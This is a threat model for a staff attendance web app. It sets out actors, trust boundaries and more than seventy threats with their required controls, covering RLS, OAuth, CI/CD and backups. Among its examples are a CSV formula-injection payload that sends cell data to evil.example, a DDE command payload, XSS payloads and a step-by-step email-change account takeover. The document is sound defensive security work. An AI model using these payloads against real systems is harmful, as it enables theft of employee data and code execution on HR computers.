# Threat model: attendance app

Phase 1. Written from `docs/CONTRACT.md` (v1, including section 12) while the code was still being written.
Attack cases: `security/ATTACKS.md`. Phase 2 findings: `security/REVIEW.md`.

**Severity** = impact if the control is missing.
**Critical**: anyone on the internet gets data or HR rights.
**High**: account takeover, cross-user data or a role change, needing at most a Google account or one config slip.
**Medium**: insider abuse beyond the role, integrity loss the audit still shows, targeted denial of service.
**Low**: defense in depth.

## 1. Scope and assumptions

- In scope: `supabase/schema.sql` (tables, RLS, grants, RPCs, triggers), `index.html` and `js/**`, Supabase Auth settings, the public GitHub repo, `.github/**` (Actions, Pages, Dependabot) and `scripts/**`.
- **The repo is public.** Attackers know the schema, the anon key and the project URL. No control may depend on hidden code.
- **Any Google account can get an `authenticated` JWT.** Sign-ups stay on (README Step 3) and the Google consent screen is External and published. So `authenticated` means "has a Google account", not "is an employee".
- Trusted: the Supabase project owner and repo admins. HR is trusted but audited.
- Out of scope: Supabase, Google and GitHub internals, phishing of HR, lost phones beyond sign-out.

## 2. Assets

| Asset | Why it matters |
|---|---|
| Attendance rows (status, note) | They drive pay: LOP, leave, comp-off. SL rows and notes can hold health details. |
| Role, team and active flags (`role`, `supervisor_id`, `active`) | They decide who may do what. |
| Identity link (`profiles.user_id`) | Binds a Google login to a person and that person's role. |
| Personal data in `profiles` | Names, emails, employee codes, departments. |
| Audit log | Records who changed what. Settles disputes. |
| Status codes | `present_value` and `is_comp_off` change every total, past ones included. |
| Browser session (access and refresh token in localStorage) | Bearer credentials. An HR session is full control. |
| Platform secrets: service_role or secret key, DB password (`SUPABASE_DB_URL`), JWT secret, Google client secret | Each one bypasses every control in the app. |
| Code delivery: `main`, Actions, Pages, jsDelivr | Decides what code every user runs and what SQL runs as `postgres`. |
| Availability | Supervisors mark attendance daily on phones. The free tier pauses and has quotas. |
| Exports (CSV, PDF) | Leave the system and get opened in Excel on HR PCs. |

## 3. Actors

| Actor | Starts with | Typical goal |
|---|---|---|
| A0 Anonymous internet user | Project URL and anon key (public), `schema.sql` | Read data, call RPCs, burn quota |
| A1 Google user with no profile | A valid `authenticated` JWT | Link to someone's profile, read data |
| A2 Employee | Own linked profile | See others, edit own records, become HR |
| A3 Supervisor | Writes for own team | Write outside the team, set WFH, delete, mint comp-off days, see more people |
| A4 HR, malicious or with a stolen Google account | Every app function | Change pay data, hide tracks, take over accounts |
| A5 Platform insider (Supabase member, repo admin) | SQL editor, pushes to `main`, Actions secrets | Anything. Outside app controls. |
| A6 Third-party code (jsDelivr or npm package, GitHub Action) | Runs in the page or in CI | Steal tokens or the DB URL |
| A7 Script in the app origin (XSS, browser extension) | JavaScript in the page | Read the session from localStorage |

## 4. Trust boundaries

```
Google --(B4: OAuth redirect)--> Supabase Auth --JWT--> browser
                                                         | index.html + js/* from Cloudflare Pages (B5)
                                                         | supabase-js from cdn.jsdelivr.net (B5)
                                                         v
            B1: HTTPS /rest/v1/<table>, /rest/v1/rpc/<fn>, /auth/v1/*  (anon key, user JWT)
                                                         v
PostgREST --B2: SET ROLE anon | authenticated + request.jwt.claims--> Postgres
    public: profiles, status_codes (RLS + SELECT grant); attendance, attendance_audit (no grants)
    public RPCs: SECURITY DEFINER (B3: run as the owner, skip RLS, must authorize themselves)
    private: rate_log, helpers        auth: users, identities
                                                         ^
B7: SQL editor, service key, DB URL in the Actions `production` job: bypass everything
B6: CSV export --> Excel on an HR PC
```

Trust follows who wrote a value:

| Value | Written by | Trust |
|---|---|---|
| JWT `sub`, `role`, `app_metadata` | Supabase Auth | Trusted |
| JWT `email` | Supabase Auth, but the user can change it with `auth.updateUser({ email })`, depending on Auth settings | **Not proof of the Google address** |
| JWT `user_metadata` | The user (`auth.updateUser({ data })`) | Untrusted |
| `auth.identities.identity_data` where provider is `google` | Supabase Auth, from Google | Trusted for the Google email |
| Every RPC argument, JSON key, table filter, `select` or embed, header, URL parameter | The caller | Untrusted |
| Text in the database (names, notes, labels, audit values, error messages) | Other users | Untrusted when rendered or exported |

## 5. Threats and required controls

"Check" names the cases in `security/ATTACKS.md` or the tester's tests that prove the control.

### 5.1 Access control

- **T-01 Anonymous use of the API** (Critical). How: call `/rest/v1/profiles` or `/rest/v1/rpc/save_day` with the public anon key. Control: anon holds no privilege on any table, column or sequence and may execute only `ping`. RLS is on for every table. Check: `tests/db/security.test.js` (anon cases), C-01.
- **T-02 Any Google user is `authenticated`** (High). How: sign in with any Google account, then call RPCs or select tables. Control: every RPC except `ping` and `link_profile` first requires an active profile linked to `auth.uid()`. The `profiles` and `status_codes` policies require an active, linked caller. Check: I-08, tests/db stranger reads.
- **T-03 IDOR through ids in arguments** (High). How: pass another person's profile id in `p_employee` (`get_attendance`, `get_comp_off`) or in `p_rows[].employee_id` (`save_day`). Ids leak through `marked_by`, audit rows and team lists. Control: visibility is computed from `auth.uid()` on every call. An invisible id and a non-existent id both raise `forbidden`. `save_day` checks every row before it writes, and one bad row rolls back the whole call. Check: I-01 to I-05, S-01, S-02, S-15.
- **T-04 Mass assignment** (High). How: send extra keys, such as `upsert_employee({..., role: 'hr', active: true, user_id, supervisor_id})`, or `save_day` rows carrying `marked_by`, `att_date`, `updated_at` or `id`. A single `jsonb_populate_record(null::public.profiles, p)` copies them all. Control: read only the documented keys. The server sets `marked_by`, `updated_at` and `att_date = p_date`. Role, team and active change only through their own RPCs and guards. Check: S-06, H-04, H-05.
- **T-05 Wrong role check inside definer code** (High). How: an RPC checks only "linked", or checks `current_user` or `auth.role()`. Inside SECURITY DEFINER, `current_user` is the owner, and `auth.role()` is `authenticated` for every user. Control: read role and active from `public.profiles` for `auth.uid()` on every call. Check: I-09, I-10.
- **T-06 Rights kept after demotion or deactivation** (Medium). How: a JWT stays valid for up to an hour and refreshes. A demoted supervisor keeps the `supervisor_id` links. A deactivated user keeps a token. Control: RPCs and policies read role and active live. Team links count only while the caller's role is `supervisor`, in RLS too. Never put the role in custom JWT claims. Check: I-06, I-07, tests/db demotion read test.

### 5.2 Grants and definer functions

- **T-07 Supabase default grants** (Critical). How: Supabase runs `alter default privileges in schema public grant all on tables, functions, sequences to anon, authenticated, service_role`, and Postgres gives EXECUTE on every new function to PUBLIC. A new table is fully writable, TRUNCATE included (RLS does not apply to TRUNCATE). A new function is a public `/rpc/` endpoint until revoked. Verified on PGlite (PostgreSQL 19): `revoke execute ... from anon` alone leaves anon able to execute through PUBLIC, and functions in `private` stay executable by PUBLIC until revoked there too. Control: revoke all on all tables, sequences and functions in `public` and `private` from public, anon and authenticated. Then grant back only SELECT on `profiles` and `status_codes`, EXECUTE on the 11 RPCs and read-only RLS helpers to authenticated, and `ping` to anon. This block runs at the end of every `schema.sql` run, and the DB deploy is atomic (T-37). Check: tests/db privilege tests, C-01.
- **T-08 search_path hijack of SECURITY DEFINER code** (Medium: needs some SQL access, such as an extra DB role, an extension or a bad migration). How: a definer function without its own search_path resolves `profiles`, `lower()` or `=` through the caller's path. Whoever can create objects earlier on that path supplies a fake `profiles` row with role `hr`, or a `lower()` that returns the victim's email. Even with `search_path = ''`, an unqualified table name is looked up in `pg_temp` first. Control: `set search_path = ''` on every SECURITY DEFINER function (RPCs, helpers, triggers), schema-qualified table names, and no dynamic SQL from input (only `format('%I', ...)`, `%L` or `USING`). Check: tests/db search_path test, D-01, D-02.
- **T-09 RLS bypass through views, helpers or overloads** (Medium). How: a view in `public` runs as its owner, without RLS, unless it has `security_invoker = true`. A materialized view has no RLS at all. A helper in `public` (say `is_hr(uuid)`) becomes an `/rpc/` oracle. An old overload of an RPC keeps its grants. Control: no views or materialized views in `public` unless `security_invoker`, helpers only in `private`, exactly the 11 RPC names in `public`. Check: C-03, tests/db API-surface test.

### 5.3 Identity linking (`link_profile`)

- **T-10 Takeover by changing the Auth email** (High; the first HR profile is the prize). How: `link_profile` matches `lower(auth.jwt()->>'email')`. That claim is `auth.users.email`, which a signed-in user can change with `supabase.auth.updateUser({ email })`. When email confirmations are off (autoconfirm), Supabase applies the change at once. `app_metadata.provider` stays `google`, so the provider check passes. The attack: sign in with any Google account, set the email to an unlinked profile's address (the first HR before their first login, or anyone HR just added), refresh the token, call `link_profile`, and own that profile and its role. Control: keep the provider check, and match the profile email against the Google identity instead of the JWT claim (gap G-1):
  `exists (select 1 from auth.identities i where i.user_id = auth.uid() and i.provider = 'google' and lower(i.identity_data->>'email') = <profile email> and coalesce((i.identity_data->>'email_verified')::boolean, false))`.
  Auth settings: Email provider off (README, done), Anonymous sign-ins off, Manual linking off. The current `schema.sql` follows the contract text, so it inherits this gap. Check: L-05, L-06, L-07.
- **T-11 Non-Google or spoofed identities** (High). How: sign up by email and password, phone or anonymous sign-in with the victim's address, or put `provider: 'google'` in `user_metadata`. Control: read the provider from `app_metadata` only (written by the server). Email, Phone and Anonymous providers off. Check: L-02, L-03, L-12.
- **T-12 Re-linking mistakes** (Medium). How: HR changes a linked profile's email (a typo, or an address someone else controls). `user_id` resets, and whoever holds the new address links and inherits the role. A linked profile must never move to another login while linked. Inactive profiles must not link. A missing email claim must match nothing. Control: link only profiles that are active and have `user_id is null`; keep `user_id` unique; reset the link on an email change and audit it with old and new email; record the auth uid and Google email in the `link` audit row; HR checks `link` rows. Check: L-04, L-08 to L-11, L-13, L-14.

### 5.4 Keeping an HR

- **T-13 Last-HR lockout** (Medium; recovery needs the SQL editor). How: the last active HR deactivates or demotes themselves, or another HR does it. Or `upsert_employee` flips role or active past the guard. Or an inactive HR counts as "another HR". Control: the guard in `set_active` and `set_role` counts active HRs after the change. `upsert_employee` never writes role or active. Check: H-01 to H-05.
- **T-14 Race and soft lockouts** (Low). How: two HRs demote each other at the same instant. Under READ COMMITTED each sees two active HRs and both commit. Also: changing the only HR's email, or deleting their Auth user, leaves an active HR that nobody can sign in as. Control: lock the active HR rows (`select ... for update`) before counting. The current `schema.sql` already does this; the contract should require it (G-4). Add a README recovery note: fix `profiles` in the SQL editor. Check: review only (PGlite has one connection).

### 5.5 Audit

- **T-15 Audit tampering or forged attribution** (High). How: direct writes to `attendance_audit` through default grants; `changed_by` taken from `NEW.marked_by` (client-controlled through mass assignment), or null on DELETE because `NEW` is null; an RPC path that writes attendance without firing the trigger. Control: no grants on the audit table; one trigger on `attendance` for insert, update and delete; `changed_by` is the caller's profile id from `auth.uid()` (null only for the SQL editor or service role); admin RPCs write their audit row in the same transaction; no RPC updates or deletes audit rows. Check: tests/db direct-write tests, AU-01 to AU-05, S-06, C-04.
- **T-16 Repudiation by insiders** (Low, accepted). HR is trusted but audited. SQL editor changes show `changed_by` null. The owner can still edit audit rows. Control: define audit content (G-6). The monthly audit CSV (README) keeps a copy outside the system.

### 5.6 Rate limits and availability

- **T-17 Rate-limit bypass** (Medium). How: (a) the key is a value the client chooses; (b) a parallel burst passes because count-then-insert lets N concurrent calls through; (c) a call that raises rolls back its own log row, so only successful calls count; (d) per-RPC buckets multiply the budget (the current `schema.sql` counts per user and per RPC, so writes allow 30 per minute for each write RPC); (e) the log is writable. Control: key on `auth.uid()`; take a per-user `pg_advisory_xact_lock` before count and insert; fix the bucket rule in the contract (G-5); keep the log in `private` with no grants; prune old rows. Accept (c). Check: R-01 to R-07, review R-08.
- **T-18 Quota exhaustion with the anon key** (Low, accepted). How: unlimited requests to PostgREST, Auth, Realtime and `ping`; Google users with no profile have no rate-limit row; huge `p_rows`; 366-day reads for all staff near the statement timeout (about 8 s for `authenticated`). Control: cheap checks first (array length, date range) before real work. Accept the platform limits.
- **T-19 Paused or lost free project** (Low). Control: the keep-alive workflow, the daily Google Drive backup (5.28), and the monthly HR CSV export (README).

### 5.7 Browser

- **T-20 Stored XSS through data** (High: the tokens sit in localStorage, so one XSS on an HR screen gives full control). Sources: `full_name`, `email`, `emp_code`, `department`, `note`, status `label`, audit old and new values, raw Postgres error text (it echoes input, for example `invalid input syntax for type uuid: "<img ...>"`), and Google `user_metadata` (name and avatar URL, writable by the user). Control: `textContent`, or `setAttribute` on non-URL attributes, only. Never `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `new Function` or string timers. Show `profiles.full_name`, never `user_metadata`. No `href` or `src` built from data. Check: F-04, F-05.
- **T-21 DOM XSS through the URL** (High). How: `?error_description=<img src=x onerror=...>` comes back from the OAuth callback or from a crafted link; any `?next=` style parameter. Control: never render URL parameters as HTML, show fixed text for sign-in errors, and accept no redirect parameter. Check: F-06.
- **T-22 CSV formula injection** (Medium). How: a supervisor's note `=HYPERLINK("https://evil.example/?d="&B2,"Open")`, or a name like `@SUM(1+1)*cmd|' /C calc'!A0`, runs when HR opens the export in Excel. Control: the `toCsv` guard (contract section 10), and every export goes through `toCsv`. Check: `tests/report.test.js` guard cases, F-03.
- **T-23 CDN supply chain** (Medium). How: supabase-js loads from cdn.jsdelivr.net. The `+esm` output is built by jsDelivr, and its nested imports cannot carry SRI. A compromised CDN or package reads every user's token. Control: exact version pin (done) and a narrow CSP (T-24). Optional: serve a vendored single-file build from `js/vendor/` and drop the CDN (G-7).
- **T-24 CSP too broad** (Medium). How: `script-src https://cdn.jsdelivr.net` allows any file of any npm package or GitHub repo that jsDelivr serves, so an HTML-injection bug becomes script execution (`<script src="https://cdn.jsdelivr.net/gh/attacker/x/x.js">`). `connect-src https://*.supabase.co` lets injected code send tokens to the attacker's own Supabase project. Control: the CSP in G-7. Check: F-07.
- **T-25 Clickjacking** (Low). How: a framed copy of the app is already signed in (localStorage), and a click on "Make HR" or "Deactivate" gets stolen. A meta CSP cannot set `frame-ancestors`. Control: Cloudflare Pages can send real headers from a `_headers` file: `Content-Security-Policy: frame-ancestors 'none'` (plus the full CSP), and stop rendering when `window.top !== window.self` as a fallback. Check: F-07, CI-02b.

### 5.8 OAuth and sessions

- **T-26 Redirect allowlist misconfiguration** (High). How: a wildcard redirect URL (`https://*.pages.dev/**`, `**`) lets an attacker start a sign-in whose `redirect_to` is their own site. The victim, already signed in to Google, lands there with tokens (implicit flow) or with a code the attacker redeems using their own PKCE verifier. PKCE does not stop this. Control: exact Site URL and Redirect URLs (README Step 4, done); the Google client's only redirect URI is the Supabase callback (README Step 2, done); the app sends a constant `redirectTo` and never takes one from the URL. Optional: remove `http://localhost:5173/` from the production project after go-live. Port 5173 is Vite's default, so any local dev server there would receive tokens. Check: M-01, F-08.
- **T-27 Tokens in the URL and login CSRF** (Medium). How: supabase-js defaults to the implicit flow. Access and refresh tokens arrive in the URL fragment (browser history, screenshots), and a crafted `#access_token=...` link signs a victim into the attacker's account. Control: `flowType: 'pkce'` (G-8). Check: F-08.
- **T-28 Session tokens in localStorage** (Medium, partly accepted). How: supabase-js stores the access and refresh token in localStorage (`sb-<ref>-auth-token`). Any XSS or browser extension can read them, and a shared site phone stays signed in. Static hosting cannot use httpOnly cookies. Control: T-20, T-21 and T-24 are the real control. Add a visible Sign out that calls `supabase.auth.signOut()` (it revokes the refresh token). Refresh-token rotation is on by default. Decide on `sessionStorage` for shared phones (G-8). Check: F-08.

### 5.9 Data exposure through PostgREST

- **T-29 Profile over-exposure** (Medium). How: `GET /rest/v1/profiles?select=*` returns every readable column (`user_id`, `email`) of every visible row. Embeds (`?select=*,boss:supervisor_id(*)`) and filters (`?email=like.*a*`) run under the same RLS. A policy `TO public`, a `USING (true)`, a missing active check or a demoted supervisor's links exposes everyone. Control: the policy implements the visibility rule exactly; the `status_codes` policy requires an active, linked caller; decide whether to hide `user_id` with a column grant (G-11). Check: tests/db read tests, P-01, P-02, C-02.
- **T-30 The row cap is not a control** (Low). `max_rows` (1000) only truncates. Callers page with Range or offset, and an HR list longer than 1000 rows would silently lose rows. Control: RLS, and RPCs return one `jsonb` value (contract section 6).
- **T-31 Schema discovery** (Low). The schema is public anyway. The OpenAPI document at `/rest/v1/` and pg_graphql introspection show what a role can use. Control: closed grants keep anon's view empty. Optional: disable pg_graphql if nothing uses it.

### 5.10 Insiders and business rules

- **T-32 Supervisor fraud** (Medium). How: mark team members P or OD on past Sundays (each one is a paid comp-off day), rewrite up to 366 days of team history (CL to LOP), or two supervisors put each other in their teams and mark each other. Control: writes only for the own team, no delete, no WFH, no self-marking, full audit, and a short supervisor date window (G-3). HR reviews the audit log. Check: S-13.
- **T-33 Malicious or hijacked HR** (High impact, accepted). HR can do everything, including pointing a profile's email at their own Google account or changing a code's `present_value`, which changes past totals. Control: audit, Google 2-Step Verification on every HR account, few HR users.
- **T-34 WFH rule through an alias code** (Low, accepted). The WFH rule keys on the literal code `WFH`. HR can create, say, `REMOTE` with present value 1 and give it to anyone. HR-only and audited.

### 5.11 Secrets, CI/CD and platform

- **T-35 Secret leakage** (Critical). The service_role or secret key, the DB password or `SUPABASE_DB_URL`, the JWT secret and the Google client secret. Control: none of them in the repo (public), the page, workflow logs or artifacts. `SUPABASE_DB_URL` lives only in the `production` job that runs psql, and that job runs no `npm install` (done). Rotate on any leak. Check: F-10.
- **T-36 Malicious change through the repo** (High). Whoever merges to `main` controls the JavaScript every user runs and the SQL that runs as `postgres`. Control: branch protection with required CI (README Step 9), a `production` environment with a required reviewer (README Step 8 calls it optional; make it required), 2FA on GitHub, actions pinned by SHA (done), no `pull_request_target` (done), and reviewed Dependabot PRs.
- **T-37 Half-applied schema** (Medium). How: `psql -v ON_ERROR_STOP=1 -f supabase/schema.sql` without `--single-transaction` commits every statement before the one that fails. A run that creates a new function and then fails before the closing revoke and grant block leaves that function executable by anon (Supabase defaults) in production until the next good run. Control: `psql --single-transaction` in `db-deploy.yml` (G-15).
- **T-38 Exposed `private` schema** (Medium). If someone adds `private` to the API's "Exposed schemas", the helpers and the rate log become reachable. Control: expose only `public` (and `graphql_public`). Check: M-03.
- **T-39 Platform accounts** (High). Supabase dashboard members bypass every control. Control: 2FA on Supabase and GitHub, 2-Step Verification on HR Google accounts, few members. Check: M-05.

### 5.12 Privacy

- **T-40 Personal data** (Low to Medium). Names, emails, sick-leave rows, free-text notes (possibly health details), audit history that keeps old notes forever, monthly CSV files on HR PCs. Control: a "no medical details" hint next to the note field; supervisors see only their team; exports only by HR, or of one's own records; no analytics, web fonts or other third-party calls; HR decides on retention.

### 5.13 Public repo and CI/CD (`.github/**`, `scripts/**`)

Workflows as of this pass: `ci-deploy.yml`, `db-deploy.yml`, `keepalive.yml`, `codeql.yml`, plus `dependabot.yml`. Checks are in `security/ATTACKS.md` section 12. T-35 to T-37 above also apply.

- **T-41 Every RPC is reachable by any Google user** (High, restates T-02 for the public anon key). The anon key and project URL are public by design. Anyone can turn them into an `authenticated` session with any Google account. Control: every RPC, and every RLS policy, refuses a caller without an active linked profile, and none needs the key to be secret. Check: I-08, L-01, tests/db stranger reads.
- **T-42 Secrets in the repo, logs or artifacts** (Critical). How: a service key or `SUPABASE_DB_URL` committed to the repo (public, and git history keeps it after deletion); a step that echoes it, `set -x`, or prints it URL-encoded (GitHub masks only the exact secret string); a test job that gets the secret. Control: the secret is used only in the `db-deploy` `deploy` job, through `env`, and never printed (done). Turn on GitHub secret scanning and push protection (free for public repos). If a secret ever lands in a commit, rotate it first, then clean the history. Check: CI-01, CI-02, F-10.
- **T-43 Employee data in public logs or artifacts** (Medium). How: Actions logs and artifacts of a public repo are readable by anyone. `psql` prints any `select` output in `schema.sql`, and Postgres error DETAIL lines contain row data. For example, a unique violation prints `Key (email)=(someone@gmail.com) already exists.` into the DB-deploy log. Tests run only on fixture data (`example.com`). Control: `psql -q -v VERBOSITY=terse` (drops DETAIL) and no data-returning `select` in `schema.sql`; tests never connect to the live database; the only artifact is the Pages bundle (`index.html`, `css`, `js`) (done). (G-16) Check: CI-03.
- **T-44 Workflow permissions too broad** (Medium). How: a write-scoped `GITHUB_TOKEN` lets any compromised step push code or edit releases. Control: top-level `permissions: contents: read` in every workflow; only CodeQL adds `security-events: write`; the Cloudflare deploy needs no GitHub write scope (done). `checkout` uses `persist-credentials: false` (done). Repo setting: default workflow permissions read-only, and "Allow GitHub Actions to create and approve pull requests" off. Check: CI-04.
- **T-45 Fork PRs and `pull_request_target`** (High if used). How: `pull_request_target` runs with secrets and a write token in the context of the base repo; checking out the PR head in it runs the attacker's code with those secrets. Plain `pull_request` from a fork gets a read-only token and no secrets, but still runs the fork's `npm ci` and `npm test` on a GitHub runner. Control: no `pull_request_target` and no `workflow_run` chained to PR runs (done); `db-deploy` triggers only on push to `main` and manual runs from `main` (done); repo setting "Require approval for all outside collaborators" before fork workflows run. Check: CI-05.
- **T-46 Unpinned or compromised third-party code in CI** (Medium). How: a moved action tag, or an npm install script, runs inside a job. Control: every action pinned to a full commit SHA with a version comment (done); Dependabot proposes updates as reviewed PRs (done); `npm ci` from the committed lockfile (done). Optional: `npm ci --ignore-scripts` (the only dependency, `@electric-sql/pglite`, has no install scripts today). Check: CI-06.
- **T-47 DB deploy changes the live database** (High). How: the `deploy` job runs `supabase/schema.sql` as `postgres` on every push to `main` that touches it, or on a manual run. Anyone who can merge to `main`, or who has write access (needed for manual runs), can run any SQL on production. A destructive change (`drop table`, `truncate`, `alter table ... drop column`, an unbounded `delete` or `update`) can pass tests, because tests build a fresh database. Control: branch protection with a required PR and CI (README Step 9); the `production` environment with a **required** reviewer and `main` only (README Step 8, make it required); `--single-transaction` (G-15); a CI step that fails on destructive statements in `schema.sql` (G-17); the monthly CSV backup as the restore path. `first_hr.sql` never runs in CI (done). Check: CI-07, CI-08.
- **T-48 Local dev server `scripts/serve.mjs`** (Low). Reviewed: binds to `127.0.0.1`, GET and HEAD only, rejects NUL, backslashes and every dot-led segment (`..`, `.git`, `.env`), and checks that the resolved path stays under the repo root. Remaining risks: (a) it serves the whole repo root, so any non-dot secret file a developer drops there is readable at `localhost:5173`; (b) it ignores the `Host` header, so a malicious web page can use DNS rebinding to read those files through the developer's browser; (c) symlinks inside the repo are followed. Control: return 403 unless `Host` is `localhost:5173` or `127.0.0.1:5173`, and optionally serve only `index.html`, `css/` and `js/` (G-18). Check: CI-09.

### 5.14 Backups on the owner's PC: retired (S-08)

The PC backup (`backup.ps1`, `pg_dump` to Google Drive, unencrypted) and its threats T-49 to T-53 are gone; the GitHub backup in 5.17 replaced it, and the Drive backup in 5.28 replaced that.
- **T-54 Deleted data lingers in backups** (Info) still holds. A removed person's data stays in the monthly Drive files for up to 365 days, plus 30 days in the Drive trash after pruning,, and in any offline copies. State this in the staff privacy notice.

### 5.15 Turnstile gate before Google sign-in (`js/gate.js`, `functions/api/verify.js`)

| ID | Threat | Rating | Control |
|---|---|---|---|
| T-55 | A bot skips the gate by calling Supabase's public Google authorize URL directly | Accepted | UI gate only. Access is still decided by the Google-verified email, profiles and RLS. |
| T-56 | A flood of forged-Origin POSTs spends the Functions daily quota, so `/api/verify` stops answering | Low (mitigated, S-06) | The gate fails open: only a 403 refuses (`js/gate-verdict.js`), so a spent quota, a 5xx, a 429 or a timeout lets sign-in go ahead. Off switch: `TURNSTILE_SITE_KEY = ''`. Never put a 403-blocking WAF or bot rule on `/api/verify`. |
| T-57 | A new file in `functions/` becomes a public route that `connect-src 'self'` can reach | Low | CI-13 allows only `api/verify.js`; no `_worker.js` or `_routes.json`. |
| T-58 | The Turnstile secret leaks through the repo or `.dev.vars` | Low | Pages encrypted secret only. CI-01 flags `0x4AAAAAAA` keys; CI-01d requires `.dev.vars` in `.gitignore`. |

### 5.16 Sign-out timer (`js/session.js`): client-side limits only

| ID | Threat | Rating | Control |
|---|---|---|---|
| T-59 | An unattended, signed-in PC is used by someone else | Low (reduced) | Sign-out after 15 min idle and 8 h from sign-in, across tabs. The auth session lives in sessionStorage, so closing the browser ends it too. |
| T-60 | The limits are bypassed: the user edits `ippe.signedInAt`, freezes the page, or replays the refresh token | Accepted | The limits are client-side only. Supabase's server-side time-box and inactivity timeout are Pro-plan only. A refresh token works until it is revoked. |
| T-61 | A copied access token is used after a timeout | Low | `signOut` revokes this session's refresh token on a best-effort basis. The access token stays valid until it expires (default 1 h). |
| T-62 | Unsaved marks are dropped by a timeout | Low (integrity: none) | Nothing partial is written. The idle warning gives 60 s and the cap warning 5 min. The supervisor re-marks. |

### 5.17 Daily encrypted backup in a private GitHub repo (`scripts/backup/backup-repo-workflow.yml`, `scripts/backup/*.mjs`, S-08): retired

**Retired on 2026-12-22.** The Google Drive backup in 5.28 replaced it. 21dc116 deleted the template, and 13c1b91 removed export, keygen, seal and the public key. This section stays as history, and T-63 to T-74 are not reused. A new database never has `backup_reader`, and every schema run leaves an existing one with no login, no password and no grants (T-144). The owner still deletes the `SUPABASE_BACKUP_DB_URL` secret and the old releases in the private repo.

**The flow.** The private repo `ippe-attendance-backups` holds the workflow (a copy of the template), the repository secret `SUPABASE_BACKUP_DB_URL`, and the backups as release assets. It is in the HR GitHub account, separate from the code account (master, S-08). Public docs and tests never name that account. The public repo holds no backup workflow and no DB secret (CI-02, CI-02b, CI-02d).

Each day at 13:00 UTC, one job does the following:
1. It checks out this public repo at a full commit SHA (`CODE_REF`), without credentials.
2. It runs `export.mjs` as `backup_reader`. The export encrypts in memory with AES-256-GCM. A per-file key is wrapped with RSA-OAEP-SHA256 to the committed public key, and the header is the GCM additional data.
3. It stores the single `.bin` as a `daily-` (or `monthly-`) release.
4. It prunes old releases using the job's own `GITHUB_TOKEN` (`contents: write`).

Restore runs on the owner's PC, with the private key and its passphrase.

| ID | Threat | Rating | Control |
|---|---|---|---|
| T-63 | Data or secrets reach the Actions log | Low | The logs are private: collaborators only. On success, export prints nothing (`>/dev/null`). On failure it prints only "failed at <step> (<code>)" (CI-15). The template has no tracing, no echo of secrets, no cat, head or similar of data, no summary and no artifacts (CI-14). `gh` prints only release URLs and tag names. |
| T-64 | Someone runs the job or reads the repository secret | Low | Triggers are schedule plus `workflow_dispatch` with no inputs, and there is no `pull_request` trigger (CI-14). Anyone who can push a workflow to the private repo can read its secret, so **write access to that repo is the boundary**: the owner only, with no collaborators (README step 8). `backup_reader` can only SELECT (B-01 to B-03). |
| T-65 | `GITHUB_TOKEN` misuse | Low with T-66 | **Reach:** `contents: write` on the private repo only. That covers creating and deleting releases and tags, and pushing commits; GitHub refuses changes to workflow files pushed with this token. It cannot touch settings, secrets or other repos. Only the `gh` steps get it, and those run no npm or repo code (CI-14).<br>**Residual risk:** steps share one runner VM, so code running in the export step could plant a shim through `$GITHUB_PATH`, `$GITHUB_ENV` or sudo and capture the token in a later step. With it, that code could delete every backup or plant a forged one. A separate job would need an artifact to hand over the `.bin`, which the order forbids, so this is accepted. Mitigations: the SHA pin (T-66), an offline monthly copy (T-70), and a restore that shows the backup before it commits (T-73). |
| T-66 | Compromised public-repo code runs with the DB secret | **Low with a SHA pin, High with `main`** | **Verdict: keep `CODE_REF` a full 40-hex SHA, and bump it deliberately.**<br>With `main`, a malicious push or merge, a takeover of the code account, or a leaked token would run unreviewed code the next day. That code would hold `SUPABASE_BACKUP_DB_URL`, so it could read every employee row and send it anywhere. It would also hold the reach in T-65.<br>With a SHA, a git SHA names exactly one tree, and a commit that is rewritten away makes checkout fail, which is fail-closed. The cost is a manual bump when export code changes.<br>**Before each bump, review** `git diff <old>..<new> -- scripts/backup package.json package-lock.json`: those are all the files the job executes or trusts. A swapped `backup-public-key.pem` would encrypt future backups for someone else. The template refuses any other ref (its first step, enforced by CI-14). |
| T-67 | The GitHub account holding the backups is taken over or lost | Medium | That account holds the repo, the secret and every backup. Because it is separate from the code account, a takeover of the code account can't read or delete the backups, and with the SHA pin (T-66) it can't change what the job runs either. The code account itself has no 2FA, by the owner's decision (section 8, accepted risk); the HR account must. Controls: 2-step verification (a passkey or security key, or TOTP), recovery codes kept offline, no collaborators, and a separate account from the code (README step 8). An offline monthly copy (T-70) keeps account loss from becoming data loss. |
| T-68 | The private key or its passphrase is lost | Medium (availability) | Keep two copies of the encrypted key file, and the passphrase in a password manager. A quarterly restore drill proves both work. Losing either means no backup can be opened. |
| T-69 | The encrypted private key file leaks | Low | **Measured:** Node's encrypted PKCS#8 is PBES2, using PBKDF2-HMAC-SHA256 with **2048 iterations** and AES-256-CBC (checked with `openssl asn1parse`). That KDF is cheap (Node can't raise the count), so strength must come from the passphrase. **Ruling: a 16-character minimum is enough if the passphrase is generated by the password manager.** 16 random characters give about 95 bits, plus about 11 bits from the KDF; no stronger wrapper is needed. A human-chosen 16 characters is not enough, and a length check can't tell the difference, so the README must say "generate it". Controls: CI-01 refuses any PEM private key in the repo, and CI-01e refuses any `.pem`, `.key`, `.p12` or `.pfx` file other than the public key and wants `.gitignore` to name keygen's file. keygen writes to the home folder by default and refuses the repo, which is synced by OneDrive. |
| T-70 | Backups silently stop, or retention deletes the only good copy | Medium | Pruning runs only after a successful create (`set -e`), and matches only `^daily-YYYY-MM-DD$` (30 days) and `^monthly-YYYY-MM$` (365 days), by creation time (CI-14). Gaps:<br>- a failed run on the 1st leaves that month with no monthly backup (routed: make the monthly on the first successful run of the month);<br>- failures show only as GitHub's failure email, so the owner should check Releases monthly;<br>- the owner should download each `monthly-` `.bin` to an offline folder (it is ciphertext, so any folder is safe).<br>GitHub documents the 60-day inactivity disable for public repos, so it should not hit this private repo; the monthly check catches it anyway. |
| T-71 | The `postgres` npm package or a GitHub action is compromised | Low | Only `actions/checkout` and `actions/setup-node`, SHA-pinned (CI-14). `postgres` is pinned to exactly 3.4.11, with sha512 integrity, zero dependencies, no install script, registry-signed, and a single maintainer; the lockfile itself is pinned by `CODE_REF`. **Open:** the template runs `npm ci --omit=dev` inside the step that holds the DB URL, without `--ignore-scripts` (CI-14c, routed). |
| T-72 | Crypto scheme weaknesses | Low | Sound standard hybrid encryption: a random 32-byte key and 12-byte IV per file, the GCM tag checked, the header in the AAD, RSA-4096 required, and the bundle size capped at 512 MiB on gunzip (CI-15). Anyone holding the public key can make a valid `.bin`, so the format proves integrity, not origin (see T-73). |
